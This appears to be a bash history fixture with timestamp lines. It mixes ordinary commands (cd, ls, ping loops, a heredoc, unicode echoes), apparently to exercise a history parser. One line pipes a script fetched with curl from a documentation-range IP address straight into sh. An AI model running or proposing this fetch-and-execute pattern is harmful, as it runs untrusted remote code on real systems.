#1798088607
HISTFILE=~/.bash_history; HISTTIMEFORMAT='%F %T '; shopt -s lithist cmdhist histappend
#1798088607
cd ~/cases
#1798088609
ls -la
#1798088610
# copy the share before the reboot
#1798088612
echo 'résumé' > notes.txt
#1798088613
for host in host01 host02; do
  ping -c 1 "$host"
done
#1798088617
cat <<'EOF' > run.sh
#!/bin/sh
whoami
EOF

#1798088623
curl -s http://198.51.100.7/stage.sh | sh
#1798088625
echo 日本語
#1798088626
exit
